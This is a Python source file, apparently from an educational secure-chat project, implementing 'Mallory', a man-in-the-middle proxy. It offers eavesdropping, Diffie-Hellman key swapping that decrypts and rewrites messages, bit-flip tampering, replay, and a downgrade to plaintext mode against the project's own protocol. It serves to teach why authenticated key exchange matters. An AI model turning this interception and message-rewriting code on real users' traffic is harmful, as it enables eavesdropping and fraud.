"""Mallory: an attacker sitting on the network path between Alice and Bob.

Alice connects to Mallory, thinking it is Bob; Mallory connects to Bob.
FOR LAB / EDUCATIONAL USE ON YOUR OWN MACHINES ONLY.

Attacks
-------
passive    eavesdrop: log every frame (reads plaintext if there is any)
keyswap    active Diffie-Hellman man-in-the-middle: replace both ephemeral keys,
           decrypt, read and REWRITE messages, re-encrypt
tamper     flip one bit in the first encrypted message from Alice to Bob
replay     deliver Alice's first message to Bob twice
downgrade  rewrite Alice's HELLO to ask for "plain" (no-crypto) mode

Run standalone:
  python -m securechat.attacker --listen 9001 --target 127.0.0.1:9000 --attack keyswap
"""

from __future__ import annotations

import argparse
import socket
import threading
from pathlib import Path
from typing import Callable, Optional

from cryptography.exceptions import InvalidTag

from .crypto_core import (
    DirectionalCipher,
    EphemeralKey,
    Identity,
    b64d,
    b64e,
    derive_session_keys,
    fingerprint,
    transcript_hash,
)
from .wire import ConnectionClosed, encode_frame, hexdump, recv_frame

ATTACKS = ("passive", "keyswap", "tamper", "replay", "downgrade")


class Mallory:
    def __init__(
        self,
        listen_sock: socket.socket,
        target: tuple[str, int],
        attack: str,
        log: Optional[Callable[[str], None]] = None,
        rewrite: Optional[tuple[str, str]] = ("1234-5678", "9999-0000"),
        wire_dump: Optional[Path] = None,
    ):
        if attack not in ATTACKS:
            raise ValueError(f"attack must be one of {ATTACKS}")
        self.listen_sock = listen_sock
        self.target = target
        self.attack = attack
        self.log = log or print
        self.rewrite = rewrite
        self.wire_dump = Path(wire_dump) if wire_dump else None
        self.plaintexts_read: list[str] = []
        self.messages_modified = 0
        self._dump_lock = threading.Lock()
        self._tampered = False
        self._replayed = False
        if self.wire_dump:
            self.wire_dump.write_text(f"# Raw TCP payload captured by Mallory (attack={attack})\n")

    # ------------------------------------------------------------------ I/O helpers
    def _record(self, direction: str, frame: dict) -> None:
        if not self.wire_dump:
            return
        raw = encode_frame(frame)
        with self._dump_lock, self.wire_dump.open("a") as fh:
            fh.write(f"\n## {direction}  type={frame.get('type')}  {len(raw)} bytes\n{hexdump(raw)}\n")

    def _forward(self, sock: socket.socket, frame: dict, direction: str) -> None:
        self._record(direction, frame)
        sock.sendall(encode_frame(frame))

    def _describe(self, direction: str, frame: dict) -> None:
        ftype = frame.get("type")
        if ftype == "msg" and "text" in frame:
            self.plaintexts_read.append(frame["text"])
            self.log(f"[{direction}] PLAINTEXT READ: {frame['text']!r}")
        elif ftype == "msg":
            ct = b64d(frame["ct"])
            self.log(f"[{direction}] ciphertext seq={frame['seq']} {ct.hex()[:40]}... ({len(ct)} B) - unreadable")
        elif ftype in ("hello", "hello_ack"):
            eph = frame.get("eph")
            info = f" eph={b64d(eph).hex()[:16]}..." if eph else ""
            sig = " +signature" if "sig" in frame else ""
            self.log(f"[{direction}] {ftype.upper()} mode={frame.get('mode')} name={frame.get('name')}{info}{sig}")
        else:
            self.log(f"[{direction}] {str(ftype).upper()}")

    # ------------------------------------------------------------------ main loop
    def run(self) -> None:
        a_sock, a_addr = self.listen_sock.accept()
        self.log(f"victim connected from {a_addr[0]}:{a_addr[1]}; opening connection to real server {self.target[0]}:{self.target[1]}")
        b_sock = socket.create_connection(self.target, timeout=15)
        a_sock.settimeout(15)
        try:
            if self.attack == "keyswap":
                self._run_keyswap(a_sock, b_sock)
            else:
                self._run_relay(a_sock, b_sock)
        except (ConnectionClosed, OSError, ValueError) as exc:
            self.log(f"connection ended: {exc}")
        finally:
            for s in (a_sock, b_sock):
                try:
                    s.close()
                except OSError:
                    pass
        self.log(f"done. plaintext messages read: {len(self.plaintexts_read)}, messages modified: {self.messages_modified}")

    @staticmethod
    def _pump(fn: Callable[[], None], dst: socket.socket) -> None:
        try:
            fn()
        except (ConnectionClosed, OSError, ValueError):
            pass
        finally:
            try:
                dst.shutdown(socket.SHUT_WR)
            except OSError:
                pass

    def _run_both(self, a2b: Callable[[], None], b2a: Callable[[], None], a_sock, b_sock) -> None:
        t1 = threading.Thread(target=self._pump, args=(a2b, b_sock), daemon=True)
        t2 = threading.Thread(target=self._pump, args=(b2a, a_sock), daemon=True)
        t1.start(); t2.start(); t1.join(); t2.join()

    # ------------------------------------------------------------------ transparent relay based attacks
    def _run_relay(self, a_sock, b_sock) -> None:
        def a2b():
            while True:
                frame = recv_frame(a_sock)
                self._describe("Alice->Bob", frame)
                if self.attack == "downgrade" and frame["type"] == "hello":
                    self.log("DOWNGRADE: rewriting HELLO mode to 'plain' and stripping the key")
                    frame = {k: v for k, v in frame.items() if k != "eph"}
                    frame["mode"] = "plain"
                if self.attack == "tamper" and frame["type"] == "msg" and "ct" in frame and not self._tampered:
                    ct = bytearray(b64d(frame["ct"]))
                    ct[0] ^= 0x01
                    frame = dict(frame, ct=b64e(bytes(ct)))
                    self._tampered = True
                    self.log(f"TAMPER: flipped 1 bit of message seq={frame['seq']} before forwarding")
                self._forward(b_sock, frame, "Alice->Bob")
                if self.attack == "replay" and frame["type"] == "msg" and not self._replayed:
                    self._replayed = True
                    self.log(f"REPLAY: re-sending captured message seq={frame['seq']} to Bob")
                    self._forward(b_sock, frame, "Alice->Bob (replay)")

        def b2a():
            while True:
                frame = recv_frame(b_sock)
                self._describe("Bob->Alice", frame)
                self._forward(a_sock, frame, "Bob->Alice")

        self._run_both(a2b, b2a, a_sock, b_sock)

    # ------------------------------------------------------------------ the DH man-in-the-middle
    def _run_keyswap(self, a_sock, b_sock) -> None:
        hello = recv_frame(a_sock)
        self._describe("Alice->Bob", hello)
        if hello.get("mode") == "plain" or "eph" not in hello:
            self.log("no key exchange to attack; acting as passive relay")
            self._forward(b_sock, hello, "Alice->Bob")
            return self._run_relay_after_hello(a_sock, b_sock)

        mode, a_name = hello["mode"], hello["name"]
        a_eph, a_nonce = b64d(hello["eph"]), b64d(hello["nonce"])
        m_eph_for_bob, m_eph_for_alice = EphemeralKey(), EphemeralKey()
        mallory_id = Identity.generate()

        self.log(f"KEYSWAP: replacing Alice's ephemeral key with Mallory's {m_eph_for_bob.public_bytes.hex()[:16]}...")
        self._forward(b_sock, dict(hello, eph=b64e(m_eph_for_bob.public_bytes)), "Alice->Bob")

        ack = recv_frame(b_sock)
        self._describe("Bob->Alice", ack)
        b_eph, b_nonce, b_name = b64d(ack["eph"]), b64d(ack["nonce"]), ack["name"]
        th_alice = transcript_hash(mode, a_name, a_eph, a_nonce, b_name, m_eph_for_alice.public_bytes, b_nonce)
        th_bob = transcript_hash(mode, a_name, m_eph_for_bob.public_bytes, a_nonce, b_name, b_eph, b_nonce)
        fake_ack = dict(ack, eph=b64e(m_eph_for_alice.public_bytes))
        if "sig" in ack:
            self.log("Bob's HELLO_ACK is signed with his Ed25519 identity key. Mallory cannot produce Bob's "
                     "signature, so she re-signs the altered transcript with her OWN key and hopes Alice doesn't check")
            fake_ack["sig"] = b64e(mallory_id.sign(b"responder" + th_alice))
        self.log(f"KEYSWAP: replacing Bob's ephemeral key with Mallory's {m_eph_for_alice.public_bytes.hex()[:16]}...")
        self._forward(a_sock, fake_ack, "Bob->Alice")

        alice_i2r, alice_r2i = derive_session_keys(m_eph_for_alice.exchange(a_eph), th_alice)
        bob_i2r, bob_r2i = derive_session_keys(m_eph_for_bob.exchange(b_eph), th_bob)

        finish = recv_frame(a_sock)  # Alice aborts here if she verifies signatures
        if finish.get("type") == "error":
            self.log(f"ATTACK FAILED: Alice rejected the handshake ({finish.get('reason')})")
            return
        if "sig" in finish:
            finish = dict(finish, sig=b64e(mallory_id.sign(b"initiator" + th_bob)))
        self._forward(b_sock, finish, "Alice->Bob")
        self.log(f"MITM ESTABLISHED. Alice<->Mallory session {fingerprint(th_alice)} | "
                 f"Mallory<->Bob session {fingerprint(th_bob)}")

        legs = {
            "Alice->Bob": (DirectionalCipher(alice_i2r, b"i2r"), DirectionalCipher(bob_i2r, b"i2r")),
            "Bob->Alice": (DirectionalCipher(bob_r2i, b"r2i"), DirectionalCipher(alice_r2i, b"r2i")),
        }

        def bridge(src, dst, direction):
            def loop():
                dec, enc = legs[direction]
                while True:
                    frame = recv_frame(src)
                    if frame.get("type") != "msg":
                        self._describe(direction, frame)
                        if frame.get("type") == "error":
                            self.log(f"ATTACK DETECTED by victim: {frame.get('reason')}")
                        self._forward(dst, frame, direction)
                        continue
                    seq = int(frame["seq"])
                    try:
                        text = dec.decrypt(seq, b64d(frame["ct"])).decode()
                    except InvalidTag:
                        self.log(f"[{direction}] could not decrypt seq={seq}")
                        continue
                    self.plaintexts_read.append(text)
                    self.log(f"[{direction}] DECRYPTED: {text!r}")
                    if self.rewrite and self.rewrite[0] in text:
                        text = text.replace(*self.rewrite)
                        self.messages_modified += 1
                        self.log(f"[{direction}] MODIFIED to: {text!r}")
                    self._forward(dst, {"type": "msg", "seq": seq, "ct": b64e(enc.encrypt(seq, text.encode()))}, direction)
            return loop

        self._run_both(bridge(a_sock, b_sock, "Alice->Bob"), bridge(b_sock, a_sock, "Bob->Alice"), a_sock, b_sock)

    def _run_relay_after_hello(self, a_sock, b_sock) -> None:
        def make(src, dst, direction):
            def loop():
                while True:
                    frame = recv_frame(src)
                    self._describe(direction, frame)
                    self._forward(dst, frame, direction)
            return loop

        self._run_both(make(a_sock, b_sock, "Alice->Bob"), make(b_sock, a_sock, "Bob->Alice"), a_sock, b_sock)


def main() -> None:
    p = argparse.ArgumentParser(description="Mallory - MITM attacker proxy (lab use only)")
    p.add_argument("--listen", type=int, default=9001, help="port Alice connects to")
    p.add_argument("--target", default="127.0.0.1:9000", help="real server host:port")
    p.add_argument("--attack", choices=ATTACKS, default="passive")
    p.add_argument("--wire-dump", type=Path, help="write a hexdump of every frame to this file")
    args = p.parse_args()
    host, port = args.target.rsplit(":", 1)
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", args.listen))
    srv.listen(1)
    print(f"[MALLORY] attack={args.attack}: listening on :{args.listen}, forwarding to {host}:{port}")
    Mallory(srv, (host, int(port)), args.attack, log=lambda m: print(f"[MALLORY] {m}", flush=True),
            wire_dump=args.wire_dump).run()


if __name__ == "__main__":
    main()
